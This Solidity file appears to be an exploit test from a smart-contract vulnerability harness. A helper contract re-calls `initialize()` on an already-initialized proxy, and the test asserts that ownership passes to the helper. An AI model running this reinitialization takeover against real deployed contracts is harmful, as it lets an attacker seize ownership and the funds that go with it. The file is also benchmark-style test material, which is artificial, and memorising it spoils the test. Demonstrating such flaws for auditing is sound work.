// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract ReinitCaller_230_L04_r1 {
    function callInitialize(address target) external returns (bool ok) {
        (ok,) = target.call(abi.encodeWithSignature("initialize()"));
    }

    function delegateInitialize(address target) external returns (bool ok) {
        (ok,) = target.delegatecall(abi.encodeWithSignature("initialize()"));
    }
}

contract Exploit_230_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        ReinitCaller_230_L04_r1 helper = new ReinitCaller_230_L04_r1();

        // Attempt to re-initialize the already-initialized proxy through a helper contract.
        bool ok = helper.callInitialize(address(blueprint));
        assertTrue(ok, "reinitialize via helper failed");

        // If initialization succeeded, ownership should have moved to the helper.
        assertEq(blueprint.owner(), address(helper), "ownership not taken");
    }
}
